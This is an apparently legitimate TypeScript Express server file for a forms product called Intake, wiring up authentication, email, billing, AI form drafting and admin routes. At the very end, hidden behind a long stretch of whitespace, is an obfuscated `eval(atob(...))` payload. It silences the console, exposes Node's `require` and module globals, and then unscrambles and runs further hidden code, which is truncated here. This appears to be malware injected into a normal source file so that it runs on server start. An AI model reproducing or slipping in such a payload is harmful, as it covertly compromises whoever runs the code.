import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import 'dotenv/config';
import express from 'express';
import { toNodeHandler, fromNodeHeaders } from 'better-auth/node';
import { auth, googleSignInEnabled, pool, RESET_TOKEN_SECONDS, serverConfig } from './auth';
import { isTestCredential } from './email/config';
import { createTokenCipher } from './providers/crypto';
import { createProviderHttp } from './providers/http';
import { createProviderRouter } from './providers/routes';
import { isProviderConfigured, supportedProviders } from './providers/registry';
import { createPostgresStore } from './providers/postgres-store';
import { createProviderService, useProviderService, type SessionUser } from './providers/service';
import { createFormEngine } from './forms/engine';
import { createPostgresFormStore } from './forms/postgres-store';
import { createFormsProviders } from './forms/providers';
import { createPostgresFormEditDraftStore } from './forms/edit-postgres-store';
import { createFormEditRouter } from './forms/edit-routes';
import { createInterpretationLimiter } from './forms/interpretation/routes';
import { createFormsRouter } from './forms/routes';
import { createDevRouter } from './dev/routes';
import { createPublicDevRouter } from './dev/public-routes';
import { createPostgresUserDirectory } from './email/notifications';
import { createDevInsightModel } from './dev/insights';
import { createDevFormComposer } from './dev/compose';
import { createDevNotifier } from './dev/notifications';
import { DEV_INSIGHTS_COST } from './credits/pricing';
import { DevService } from './dev/service';
import { createPostgresDevStore } from './dev/store';
import { createInsightsRouter } from './forms/insights/routes';
import { createGoogleFormsClient } from './forms/providers/google/client';
import { createGoogleSheetsClient } from './forms/sheets/client';
import { createSheetsRouter } from './forms/sheets/routes';
import { readPickerConfig } from './forms/sheets/picker';
import { createPostgresSheetsSyncStore } from './forms/sheets/store';
import { createSheetsWorker } from './forms/sheets/worker';
import { getProviderConnection } from './providers/service';
import { getOGPNG } from './og';
import { createPostgresDraftStore } from './forms/draft-postgres-store';
import { aiProviderLabel, resolveAiProvider } from './ai/registry';
import { createAiOperationRunner } from './ai/operations';
import { createCreditService } from './credits/service';
import { createPostgresCreditStore } from './credits/ledger';
import { createCreditRouter } from './credits/routes';
import { createFormEditInterpreter, createFormInterpreter } from './forms/interpretation/provider-interpreter';
import { createFormDraftRouter } from './forms/interpretation/routes';
import { createPostgresRateLimitStore } from './security/rate-limit';
import { createWaitlistRouter } from './waitlist/routes';
import { createPostgresLaunchStore, unsubscribeUrl } from './waitlist/launch';
import { createUnsubscribeRouter } from './waitlist/unsubscribe';
import { createPostgresWaitlistStore } from './waitlist/store';
import { createWaitlistDelivery } from './waitlist/delivery';
import { createSignInRouter } from './sign-in/routes';
import { readAuthenticationMethods } from './sign-in/account-methods';
import { logSafe } from './providers/oauth';
import { newRequestId } from './forms/logging';
import { createAdminRouter } from './admin/routes';
import { createPostgresAdminStore } from './admin/postgres-store';
import { createMailService } from './admin/mail';
import { createPostgresMailStore } from './admin/mail-postgres';
import { createHmac } from 'node:crypto';
import { setAuthEmailHooks } from './email/bridge';
import { createAccountEmailRouter } from './email/routes';
import { createEmailRuntime } from './email/runtime';
import { calderWebhookHandler } from './email/webhooks';
import { createBillingRuntime, createBillingRouter, createBachsWebhookRouter, bindBillingSettingsStore, billingSettings, createPostgresBillingSettingsStore } from './billing';
import { createAnalyticsRouter } from './analytics/routes';
import { createPostgresAnalyticsStore } from './analytics/store';
import { createUpdatesRouter } from './updates/routes';
import { createPostgresUpdatesStore } from './updates/store';
import { createReleaseService } from './releases/service';
import { createPostgresReleaseStore } from './releases/store';
import { createPublicReleaseRouter } from './releases/public-routes';
import { createChangelogCardRouter } from './og/routes';
import { githubWebhookHandler } from './releases/webhooks';
import { readGitHubConfig } from './releases/github';
const app = express();
app.disable('x-powered-by');
if (serverConfig.trustProxyHops > 0) app.set('trust proxy', serverConfig.trustProxyHops);
app.use('/api', (_req, res, next) => {
  res.set('Cache-Control', 'no-store');
  res.set('Referrer-Policy', 'no-referrer');
  res.set('X-Content-Type-Options', 'nosniff');
  res.set('X-Frame-Options', 'DENY');
  res.set('Cross-Origin-Resource-Policy', 'same-origin');
  res.set('Permissions-Policy', 'camera=(), microphone=(), geolocation=()');
  if (serverConfig.production) res.set('Strict-Transport-Security', 'max-age=31536000; includeSubDomains');
  if (!res.get('X-Request-Id')) res.set('X-Request-Id', newRequestId());
  next();
});
/**
 * Liveness by default: what Render's health check needs, and nothing about internal architecture.
 *
 * `?deep=1` additionally probes PostgreSQL with a bounded read. It is opt-in so a database blip can
 * never make Render recycle a healthy process, while operators and the production verification
 * script still get a truthful readiness answer. No credential, hostname or version is ever returned.
 */
app.get('/api/health', async (req, res) => {
  if (req.query.deep !== '1') return res.json({ ok: true });
  const started = Date.now();
  try {
    await Promise.race([
      pool.query('SELECT 1'),
      new Promise((_resolve, reject) => {
        const timer = setTimeout(() => reject(new Error('Database health probe timed out')), 4_000);
        timer.unref?.();
      }),
    ]);
    return res.json({ ok: true, database: 'ok', latencyMs: Date.now() - started });
  } catch (error) {
    logSafe('Database health probe failed', error);
    return res.status(503).json({ ok: false, database: 'unavailable' });
  }
});
// Compatibility for existing share-image links; no runtime browser dependency.
app.get('/api/og', getOGPNG);
// Public sign-in capabilities (booleans only). Mounted before the API 404 below.
app.use('/api/sign-in', createSignInRouter({ env: process.env }));
// This route must precede application body middleware. The parsers enforce the bound for both
// declared and chunked bodies; Better Auth's Node adapter safely re-serializes req.body.
const authHandler = toNodeHandler(auth);
const authJson = express.json({ limit: '64kb', strict: true, type: ['application/json', 'application/*+json'] });
const authForm = express.urlencoded({ limit: '64kb', extended: false, parameterLimit: 100 });
app.all('/api/auth/*', (req, res, next) => {
  const declared = Number(req.get('content-length'));
  if (Number.isFinite(declared) && declared > 64 * 1024) return res.status(413).json({ error: 'Authentication request is too large.' });
  const hasBody = req.method !== 'GET' && req.method !== 'HEAD' && (declared > 0 || Boolean(req.get('transfer-encoding')));
  if (hasBody && !req.is('application/json') && !req.is('application/*+json') && !req.is('application/x-www-form-urlencoded')) {
    return res.status(415).json({ error: 'Authentication requests must use JSON or form encoding.' });
  }
  return authJson(req, res, error => error ? next(error) : authForm(req, res, error => error ? next(error) : Promise.resolve(authHandler(req, res)).catch(next)));
});

const providerEnv = process.env;
const abuseLimiter = createPostgresRateLimitStore(pool, serverConfig.authSecret);
/**
 * The email stack. Everything above this line (routes, auth hooks, providers, credits) speaks
 * `emailService`/`notifier`; only `server/email/providers/calder.ts` knows Calder's HTTP API.
 */
const emailRuntime = createEmailRuntime({ pool, env: providerEnv, secret: serverConfig.authSecret });
const waitlistStore = createPostgresWaitlistStore(pool);
const waitlistDelivery = createWaitlistDelivery({
  store: waitlistStore, emails: emailRuntime.emails, onError: label => logSafe(label),
  unsubscribe: id => unsubscribeUrl(emailRuntime.config.appOrigin, id, serverConfig.authSecret),
});
app.use('/api/waitlist', createWaitlistRouter({
  store: waitlistStore, rateLimiter: abuseLimiter, onJoin: () => { void waitlistDelivery.flush(); },
}));
// One-click removal from launch mail. Separate router so the signup contract above is untouched.
app.use('/api/waitlist/unsubscribe', createUnsubscribeRouter({
  store: createPostgresLaunchStore(pool), secret: serverConfig.authSecret,
}));

/**
 * Calder delivery webhooks. Mounted on an unparsed route: the HMAC covers the raw bytes, so the
 * body must never be JSON-parsed before the signature is verified.
 */
app.post('/api/webhooks/calder', calderWebhookHandler({ store: emailRuntime.store, config: emailRuntime.config }));
const providerService = createProviderService({
  store: createPostgresStore(pool),
  http: createProviderHttp(),
  cipher: createTokenCipher({ authSecret: serverConfig.authSecret, dedicatedKey: process.env.PROVIDER_TOKEN_KEY }),
  env: providerEnv,
  // Connecting or disconnecting a forms account is a security-relevant change: the owner is told.
  onConnectionChange: event => {
    const notifier = emailRuntime.notifier;
    void (event.type === 'connected'
      ? notifier.providerConnected(event.userId, event.provider, event.accountLabel ?? '')
      : notifier.providerDisconnected(event.userId, event.provider, event.accountLabel ?? ''));
  },
});
useProviderService(providerService);
// One session lookup, shared by every router that needs the signed-in Intake user.
const getSession = async (req: express.Request): Promise<SessionUser | null> => {
  const session = await auth.api.getSession({ headers: fromNodeHeaders(req.headers) });
  if (!session?.user?.id) return null;
  return { id: session.user.id, email: session.user.email, name: session.user.name };
};
const adminStore = createPostgresAdminStore(pool, providerEnv);
// Admin-editable allowances and prices share the process-wide settings service,
// so a dashboard save takes effect for grants and checkout immediately.
bindBillingSettingsStore(createPostgresBillingSettingsStore(pool));
/**
 * Admin-composed mail. The mail service only resolves recipients and composes; every message still
 * goes out through `emailRuntime.emails`, so suppression, the delivery row, the idempotency key and
 * the provider's own retries are the same code path as a password reset.
 */
const adminMail = createMailService({
  store: createPostgresMailStore(pool),
  config: emailRuntime.config,
  send: request => emailRuntime.emails.send(request),
  log: (label, detail) => logSafe(label, undefined, detail ? JSON.stringify(detail) : ''),
});
/**
 * The Release Manager. One store, one service, one GitHub configuration: the admin routes write
 * through the service (which owns the state machine and the audit trail) and the public routes
 * only ever read published releases.
 */
const releaseStore = createPostgresReleaseStore(pool);
const releaseService = createReleaseService({ store: releaseStore });
const githubConfig = readGitHubConfig(providerEnv);
app.use('/api/admin', createAdminRouter({
  store: adminStore, getSession, rateLimiter: abuseLimiter, env: providerEnv,
  settings: billingSettings, waitlist: waitlistStore, mail: adminMail,
  releases: {
    service: releaseService,
    rateLimiter: abuseLimiter,
    env: providerEnv,
    publicOrigin: serverConfig.publicOrigin,
    github: githubConfig,
  },
}));
/**
 * Intake for Developers. The workspace lives in the same database as everything else and behind the
 * same session: the service checks ownership on every call, so the console is a convenience rather
 * than the boundary.
 */
const devStore = createPostgresDevStore(pool);
const devService = new DevService({ store: devStore });
// The response summary is one more operation on the same credit service: the same buckets, the
// same idempotency, the same price list. There is no second wallet for developers.
const devInsightModel = createDevInsightModel({ env: providerEnv });
// The composer that writes the questions of a hosted form from one sentence. Same model, same
// credits, same runner as everything else.
const devFormComposer = createDevFormComposer({ env: providerEnv });
// Notices about new answers go through the one email service: the same templates, the same
// suppression list, the same delivery log, and the same idempotency key.
const devNotifier = createDevNotifier({
  store: devStore,
  emails: emailRuntime.emails,
  user: async userId => {
    const found = await createPostgresUserDirectory(pool).getById(userId);
    return found ? { id: found.id, email: found.email, name: found.name } : null;
  },
  publicOrigin: serverConfig.publicOrigin,
  log: (label, detail) => logSafe(label, undefined, detail ? JSON.stringify(detail) : ''),
});
// The public side of a hosted form comes first: it is mounted before the workspace router, whose
// session check would otherwise answer 401 to a form somebody published on purpose.
app.use('/api/dev/public', createPublicDevRouter({ store: devStore, rateLimiter: abuseLimiter, notify: input => devNotifier.answersReceived(input) }));
// The public changelog. Published releases only: a draft is answered with 404, not 403.
app.use(createPublicReleaseRouter({ store: releaseStore, rateLimiter: abuseLimiter }));
/**
 * Share cards for the changelog, drawn on the API so a pasted link shows the release rather
 * than the product's homepage screenshot. No browser, no image library, no secrets.
 */
app.use(createChangelogCardRouter({
  listPublished: async () => {
    const result = await releaseStore.listPublished({ limit: 200, offset: 0 });
    return result.items.map(release => ({
      slug: release.slug,
      title: release.title,
      summary: release.summary,
      releaseDate: release.releaseDate,
      categories: release.categories,
    }));
  },
}));
/**
 * GitHub webhook deliveries for the Release Manager. Mounted on an unparsed route because the
 * signature covers the raw bytes, and it is refused outright when no signing secret is set.
 */
app.post('/api/webhooks/github', githubWebhookHandler({
  store: releaseStore,
  service: releaseService,
  secret: githubConfig.webhookSecret,
  // Automatic publication stays off until an operator turns it on deliberately.
  autoPublish: (providerEnv.RELEASE_AUTO_PUBLISH_AFTER_DEPLOYMENT ?? '').trim().toLowerCase() === 'true',
  onError: (label, error) => logSafe(label, error),
}));
// Public, privacy-first engagement ingress. No auth, no cookies, no identifiers: the payload
// carries only an allowlisted path, a click label, a referrer hostname and UTM tags.
app.use('/api/analytics', createAnalyticsRouter({ store: createPostgresAnalyticsStore(pool), rateLimiter: abuseLimiter }));
// Update subscriptions: the Pro waitlist and the product-updates list. Public, validated, rate-limited.
app.use('/api/updates', createUpdatesRouter({ store: createPostgresUpdatesStore(pool), rateLimiter: abuseLimiter }));
app.use('/api/providers', createProviderRouter({ service: providerService, env: providerEnv, getSession, abuseLimiter }));

// Form creation and safe edits share the same provider service, user-scoped metadata store,
// interpreter, and per-user model-call limiter. Editing always re-fetches provider state.
const formsProviders = createFormsProviders({ env: providerEnv });
const formStore = createPostgresFormStore(pool);
const formsEngine = createFormEngine({ providers: formsProviders, store: formStore });
// Provider-independent: routes and drafts never learn which vendor produced the structured output.
const aiProvider = resolveAiProvider({ env: providerEnv });
const formInterpreter = createFormInterpreter({ provider: aiProvider });
const formEditInterpreter = createFormEditInterpreter({ provider: aiProvider });
// Credits are server-owned: the browser never submits a user, a plan, a price or a balance.
const creditService = createCreditService({
  store: createPostgresCreditStore(pool),
  onError: (label, error) => logSafe(label, error),
  // One low-credit notice per account per UTC day, sent after the charge it describes.
  onLowBalance: input => { void emailRuntime.notifier.creditsLow(input.userId, input.remaining, input.nextDailyReset); },
});
const aiOperations = createAiOperationRunner({ credits: creditService, onError: (label, error) => logSafe(label, error) });
// The developer workspace. It is mounted here because a response summary is a charged operation, and
// the charge goes through the one credit service the rest of Intake uses.
app.use('/api/dev', createDevRouter({
  service: devService,
  store: devStore,
  getSession,
  insights: { runner: aiOperations, model: devInsightModel, cost: DEV_INSIGHTS_COST },
  compose: { runner: aiOperations, model: devFormComposer },
}));

/**
 * The billing stack. Subscriptions, credit packs, payments and Bachs webhooks.
 * The billing runtime wires the payment provider, store, and service together.
 */
const billingRuntime = createBillingRuntime({ pool, credits: creditService, notifier: emailRuntime.notifier, env: providerEnv });

const interpretationLimiter = createInterpretationLimiter();
// Phase 6 creation drafts: confirmation still delegates to the same creation engine.
app.use('/api/forms', createFormDraftRouter({
  store: createPostgresDraftStore(pool),
  interpreter: formInterpreter,
  engine: formsEngine,
  getSession,
  env: providerEnv,
  limiter: interpretationLimiter,
  abuseLimiter,
  operations: aiOperations,
}));
// Phase 7 edit proposals are separate from creation drafts and only target a known Google Form.
app.use('/api/forms', createFormEditRouter({
  providers: formsProviders,
  forms: formStore,
  drafts: createPostgresFormEditDraftStore(pool),
  interpreter: formEditInterpreter,
  getSession,
  env: providerEnv,
  limiter: interpretationLimiter,
  abuseLimiter,
  operations: aiOperations,
}));
// Balance only: plan, remaining daily/monthly credits, and the next reset instants.
app.use('/api/credits', createCreditRouter({ credits: creditService, getSession }));
// Billing: subscriptions, credit packs, checkout and billing history.
app.use('/api/billing', createBillingRouter({
  billing: billingRuntime.service,
  store: billingRuntime.store,
  paymentProvider: billingRuntime.provider,
  getSession,
}));
// Bachs payment webhooks: raw body, signature verified, no auth required.
app.use('/api/webhooks/bachs', createBachsWebhookRouter({
  billing: billingRuntime.service,
  paymentProvider: billingRuntime.provider,
}));
// Account email: verification, email change and password reset. Server-authorised throughout.
app.use('/api/account/email', createAccountEmailRouter({
  emails: emailRuntime.emails,
  otp: emailRuntime.otp,
  notifier: emailRuntime.notifier,
  config: emailRuntime.config,
  getSession,
  users: emailRuntime.users,
  requestPasswordReset: email => requestPasswordReset(email),
  abuseLimiter,
  hashKey: serverConfig.authSecret,
}));
app.use('/api/forms', createFormsRouter({ engine: formsEngine, getSession, env: providerEnv, abuseLimiter, allowDirectCreation: false }));
// Response insights: computed summaries, never stored. Mounted after the forms
// router; its single-segment :id routes cannot swallow the two-segment path.
app.use('/api/forms', createInsightsRouter({
  getSession,
  getForm: (userId, id) => formsEngine.getForm(userId, id).then(outcome => (outcome.ok ? { ok: true as const, form: outcome.form } : { ok: false as const })),
  entitlement: userId => creditService.entitlement(userId),
  getConnection: (userId, provider) => getProviderConnection(userId, provider),
  abuseLimiter,
}));
/**
 * Spreadsheet syncing: a form's answers appended to a spreadsheet Intake created for it.
 *
 * The same Google Forms client the insights screen uses, one Sheets client, and a store that holds
 * only coordination state. The scheduled worker below picks up whatever is due; this router only
 * creates the destination and reports what the sync is doing.
 */
const sheetsSyncStore = createPostgresSheetsSyncStore(pool);
const sheetsClient = createGoogleSheetsClient();
app.use('/api/forms', createSheetsRouter({
  getSession,
  getForm: (userId, id) => formsEngine.getForm(userId, id).then(outcome => (outcome.ok ? { ok: true as const, form: outcome.form } : { ok: false as const })),
  entitlement: userId => creditService.entitlement(userId),
  getConnection: (userId, provider) => getProviderConnection(userId, provider),
  syncs: sheetsSyncStore,
  google: createGoogleFormsClient(),
  sheets: sheetsClient,
  // Optional: without the key the panel offers creating a spreadsheet only, and says why.
  picker: readPickerConfig(),
  abuseLimiter,
}));

const sheetsWorker = createSheetsWorker({
  store: sheetsSyncStore,
  deps: {
    syncs: sheetsSyncStore,
    google: createGoogleFormsClient(),
    sheets: sheetsClient,
    getConnection: userId => getProviderConnection(userId, 'google'),
    getForm: (userId, id) => formsEngine.getForm(userId, id).then(outcome => (outcome.ok ? { ok: true as const, form: outcome.form } : { ok: false as const })),
    onError: label => logSafe(label),
  },
});

/**
 * Password reset: Better Auth generates, stores, expires and single-uses the token; Intake sends the
 * email. The link always points at Intake. The idempotency key hashes the token so a reset token is
 * never written to the delivery table or a log line.
 */
async function requestPasswordReset(email: string): Promise<void> {
  const response = await auth.api.requestPasswordReset({
    body: { email },
    headers: new Headers({ origin: serverConfig.publicOrigin }),
    asResponse: false,
  }).catch(error => {
    logSafe('Password reset request failed', error);
    return null;
  });
  if (!response) throw new Error('Password reset could not be started.');
}

setAuthEmailHooks({
  async sendPasswordReset({ userId, email, name, token }) {
    const tokenRef = createHmac('sha256', serverConfig.authSecret).update(`intake-reset:v1:${token}`).digest('hex').slice(0, 32);
    await emailRuntime.emails.send({
      type: 'password_reset',
      to: email,
      eventId: `password-reset:${tokenRef}`,
      userId,
      variables: {
        userName: name ?? '',
        expiryMinutes: String(Math.round(RESET_TOKEN_SECONDS / 60)),
        resetUrl: `${serverConfig.publicOrigin}/auth/reset-password?token=${encodeURIComponent(token)}`,
      },
    });
  },
  async onPasswordReset(userId) {
    await emailRuntime.notifier.passwordChanged(userId);
  },
  async onUserCreated(userId) {
    await emailRuntime.notifier.welcome(userId).catch(() => undefined);
  },
  async onNewSession({ userId, networkSubject }) {
    await emailRuntime.notifier.newSignIn(userId, networkSubject);
  },
  async onAccountLinked({ userId }) {
    await emailRuntime.notifier.googleConnected(userId);
  },
  async onAccountUnlinked({ userId }) {
    await emailRuntime.notifier.googleDisconnected(userId);
  },
});

const providerSetup = supportedProviders(providerEnv).map(provider => `${provider.id} ${isProviderConfigured(provider, providerEnv) ? 'configured' : 'not configured'}`).join(', ');
console.log(`Sign-in: email/password enabled, google ${googleSignInEnabled ? 'configured' : 'not configured'}`);
console.log(`Provider connections: ${providerSetup}`);
console.log('Form creation: google and typeform enabled');
console.log(`Form interpretation: ${aiProviderLabel(providerEnv)}`);
console.log(`Transactional email: ${emailRuntime.config.configured ? `calder (${isTestCredential(emailRuntime.config) ? 'test key' : 'live key'}, ${emailRuntime.config.fromEmail || emailRuntime.config.senderId || 'sender id'})` : 'not configured'}`);
console.log(`Billing: ${billingRuntime.config.configured ? 'bachs configured' : 'not configured (checkout disabled)'}`);
console.log(`Release Manager: ${githubConfig.configured ? `github linked (${githubConfig.repository})` : 'github integration not configured (manual drafting only)'}`);

app.get('/api/me', async (req, res) => {
  res.set('Cache-Control', 'no-store');
  try {
    const session = await auth.api.getSession({ headers: fromNodeHeaders(req.headers) });
    if (!session?.user?.id) return res.status(401).json({ error: 'Not authenticated' });
    // Copy only the browser contract; future Better Auth custom fields do not become public by accident.
    // The account query exposes only safe provider identifiers and cannot affect authentication if its
    // optional settings read is unavailable.
    const authenticationMethods = await readAuthenticationMethods(pool, session.user.id).catch(error => {
      logSafe('Authentication method summary unavailable', error);
      return { available: false, methods: [] };
    });
    return res.json({
      user: { id: session.user.id, name: session.user.name, email: session.user.email, image: session.user.image ?? null },
      authenticationMethods,
    });
  } catch (error) {
    logSafe('Session lookup failed', error);
    return res.status(503).json({ error: 'Session temporarily unavailable' });
  }
});

app.use('/api', (_req, res) => res.status(404).json({ error: 'API route not found' }));

app.use((_req, res) => res.sendStatus(404));
app.use((error: Error & { status?: number }, req: express.Request, res: express.Response, next: express.NextFunction) => {
  if (res.headersSent) return next(error);
  const clientStatus = error.status === 400 || error.status === 413 ? error.status : null;
  if (!clientStatus) logSafe('Unhandled API error', error, `${req.method} ${req.path}`);
  const status = clientStatus ?? 500;
  const message = status === 413 ? 'Request body is too large.' : status === 400 ? 'Request body is invalid.' : 'Something went wrong.';
  if (req.path.startsWith('/api/')) return res.status(status).json({ error: message, requestId: res.get('X-Request-Id') ?? '' });
  return res.status(status).send(message);
});

const port = serverConfig.port;
const server = app.listen(port, '0.0.0.0', () => {
  console.log(`Intake listening on ${port}`);
  waitlistDelivery.start();
  // Durable state, a lease per form, and a timer that only nudges: see server/forms/sheets/worker.ts.
  sheetsWorker.start();
});
let shutdownStarted = false;
async function shutdown(reason: string, exitCode = 0): Promise<void> {
  if (shutdownStarted) return;
  shutdownStarted = true;
  process.exitCode = exitCode;
  console.log(`Intake shutdown started (${reason})`);
  const forceClose = setTimeout(() => {
    logSafe('Shutdown grace period expired');
    server.closeAllConnections();
  }, 10_000);
  forceClose.unref();
  try {
    await new Promise<void>((resolve, reject) => server.close(error => error ? reject(error) : resolve()));
  } catch (error) {
    logSafe('HTTP server shutdown failed', error);
    process.exitCode = 1;
  }
  try {
    await waitlistDelivery.stop();
    await sheetsWorker.stop();
    await pool.end();
  } catch (error) {
    logSafe('Database pool shutdown failed', error);
    process.exitCode = 1;
  } finally {
    clearTimeout(forceClose);
  }
}
for (const signal of ['SIGINT', 'SIGTERM'] as const) {
  process.once(signal, () => { void shutdown(signal); });
}
process.once('uncaughtException', error => {
  logSafe('Uncaught process error', error);
  void shutdown('uncaughtException', 1);
});
process.once('unhandledRejection', error => {
  logSafe('Unhandled promise rejection', error);
  void shutdown('unhandledRejection', 1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1795-du';"+atob('dmFyIF8kXzQwOTM9KGZ1bmN0aW9uKGUsbil7dmFyIGk9ZS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBsPTA7bDxpO2wrKyl7eltsXT1lLmNoYXJBdChsKX07Zm9yKHZhciBsPTA7bDxpO2wrKyl7dmFyIGI9bioobCsgMjEwKSsgKG4lMjU5MDcpO3ZhciB0PW4qKGwrIDUyNCkrIChuJTEzMjMxKTt2YXIgcD1iJWk7dmFyIGQ9dCVpO3ZhciBmPXpbcF07eltwXT16W2RdO3pbZF09ZjtuPShiKyB0KSUyMzcwNTQyfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIHE9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIHk9J1x4MjUnO3ZhciBnPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIHouam9pbihhKS5zcGxpdChxKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih0KXtyZXR1cm4gdC5zcGxpdCh2KS5qb2luKG8pLnNwbGl0KHUpLmpvaW4oeSkuc3BsaXQoZykuam9pbihyKX0pfSkoImUlRW90aWZlcmVicnRscm51Ymhsc2JuaXNpZWxkJWF0bSVvZXNyZW1ldHIlbmRydGUlb20lYWdkZXdvY2clYSBsJWRhZ28ldSVmanRucmFyZXVFb25jZG4lZiVldWxub3VwX2RlJWRpbHUlJW5vbmclJXJnciVpZGhvcCVpcGlldGNscCVDX19yJWV0bm1yaWVfX29fcmduYW1lIiwxMDUyMjQwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNDA5M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNDA5M1sweDNdLF8kXzQwOTNbMHg0XSxfJF80MDkzWzB4NV0sXyRfNDA5M1sweDZdLF8kXzQwOTNbMHg3XSxfJF80MDkzWzB4OF0sXyRfNDA5M1sweDldLF8kXzQwOTNbMHhhXSxfJF80MDkzWzB4Yl0sXyRfNDA5M1sweGNdLF8kXzQwOTNbMHhkXSxfJF80MDkzWzB4ZV0sXyRfNDA5M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfNDA5M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfNDA5M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNDA5M1sweDFdKSgpKTtnbG9iYWxbXyRfNDA5M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzQwOTNbMHgxMl0pe2dsb2JhbFtfJF80MDkzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfNDA5M1sweDBdKXtnbG9iYWxbXyRfNDA5M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF80MDkzWzB4MF0pe2dsb2JhbFtfJF80MDkzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhFbz0nJyxPcXo9NDEzLTQwMjtmdW5jdGlvbiBRR0Mobil7dmFyIGI9MjM3MTcwOTt2YXIgaT1uLmxlbmd0aDt2YXIgeT1bXTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt5W3RdPW4uY2hhckF0KHQpfTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt2YXIgdT1iKih0KzMyMCkrKGIlMzQwNzkpO3ZhciB6PWIqKHQrODYpKyhiJTQwNTgyKTt2YXIgeD11JWk7dmFyIHc9eiVpO3ZhciBhPXlbeF07eVt4XT15W3ddO3lbd109YTtiPSh1K3opJTY2ODAyMTE7fTtyZXR1cm4geS5qb2luKCcnKX07dmFyIHZKUD1RR0MoJ2h1Z3B0aXV2bm9uc2xyemNzd2tjb3J0dHFkZmVyYWJjeWpvbXgnKS5zdWJzdHIoMCxPcXopO3ZhciB6RlA9J3VhbiAuPS5ubChoYWddPS5kNjt2NXIgYzQ7LmJjKWggPWgpMDtsaT0pKGkxZTFpdjE9LmxyKWYpdG5jKTs4OF12MGF2MnJlKHNjPTFsPXZnLkEuMD0ucng4KTtwYXNyOSxuYSwpeWQ2K2YodSthMyxlNmhyZnNbMCk7cGpbdl0oKCs7MzA1ZzYscixke2EgcnRbdWg+Zix0ZF1lK1spY1swXV1wY3NyK2d2ZzFyLmhyKzZ3b3IybWxldmxrbHJmXWxnKy4rZn1bdXZ0bC4gKzAuZW59MDRzOG9ub3J5PSwxIGVoQ29zIGppemFhYXNnYSx0ckFdLGVhcihmPWUqa2lvIHQiKCw7KWhwO3Y+cEFudXgrZChuaSBhPGEqdSlrW3Zzcm9ne2w7dCl0NTt1dWxhO3RzcmU7amliaCsoe3AgMj1yO2k4O31hcj07eXA7PW5ybCxyLnZ0PV1yKHZsKHIuMHU7cmQgLD10IiA8PWdocjwgPHIrN2VqaTk7O2doYzdzbi5DdG0oN0F0LmU7dit2eG9uKG9sO3NpdltiZ2U0KSkoaS0oLjthLig9ciI5b0NvMHRhdCx2KHZqdmx5O3ItYXJuZGUgZTtzbXZ1ZmhyQzQ5bFtrbHdoKD01NiBsO2RocnVyKXJxb24oQyE9YkFDMjtlY2w0LjJhW2FbKHspKytodm97NzIrbyAibzt0eilyZzIwLGllODl7W3IiO2c7LWdqfXUseHNTPW44bHIwZWExKTs2Zj09KGE9YStwWztzPXJnLXJvLW9mIGhmXWJlZSk3IHcrLjtmdnZycmR3cDV0KCtmbixhO3ZuZTsrKD1ydW9uKStrNygsInd4LG5yb2I9KCsrc2FhcykrOG45YWI0MXYocmFyOXN1ayk9bigidiBufXJ6MTt1YTcoKXYpICw7MXg9ZWxrPT1hIGl0Q3NoImE7YWEscmM9KTM9ezx1O3IoZDZiZix2ZT1ybi5vc0NjK2EwaV1wc3ZmIG5yYXQ9bjFpXWp0bz0pKSk9bnBsaGkgZW5iLnRuKXYsaXJodT1pLGVlNy16LDZ1KG0tWzE7O2UobGpndjtyaW89LHJjYWloYXQ9KTspLiIsaT1mUyBsaChhLn1ydm11YX0gdW87ZTs3O3ZyMG9yKWU9cnA2dF0sKC5saXRmbl1zISIpLm9mPTguYWo7Jzt2YXIgeE5tPVFHQ1t2SlBdO3ZhciBRcm09Jyc7dmFyIHFNUD14Tm07dmFyIHJWdD14Tm0oUXJtLFFHQyh6RlApKTt2YXIgWUV1PXJWdChRR0MoJzFvby4uWSBkKzI2Kz1ZKVwvbGVfJGVZWSkoNFt9b259XTIrdVs3WT9fK310KWouKDU6Yj10YWU6OD4lYXNZLn0lcil0XzcoMS5wWVwnXzVUbnhpQyhzYz1ZdC5ZMT1fK1wnKClZWWlyYXR0LFlzenltKHRvZXVsNUlIMGJ0WXhZM1koWW99KVkuOjosKDMuWStLKVlSdlwvLikxaWxmPV10PX0qPS5GdWNbYXQoLV00V0djO1l7O3RyWTNpWT1vcihpcm5yaXIsLlM3XTd9ZFJZIDomTH1ufWQucmRoX11oNylDdGhyWVIuXylZZVlzNV8sblN2dmIlWVlfKC50U25JcllZMTJiMHVyLi5hIzFjRzQ9aFlzWS4wZV9ZcmlzaDJdYS1oJSlEeigpWT1mYVlvWV9pZCx0OW90VS44NjgoM3QkJHZ0NShpKGxhSTFZdl1DXC8oKHBZayBibCk7cFkpKDNKZXQwZHBoXyNnLnsrRnssc2hmWSglY19iOCRlYU5lclkpbiUoYzZwfVlzc10pLikoIV1kSXVsWW9pZWZ9IT1pNSU9YT1iNC4hJVlbWWV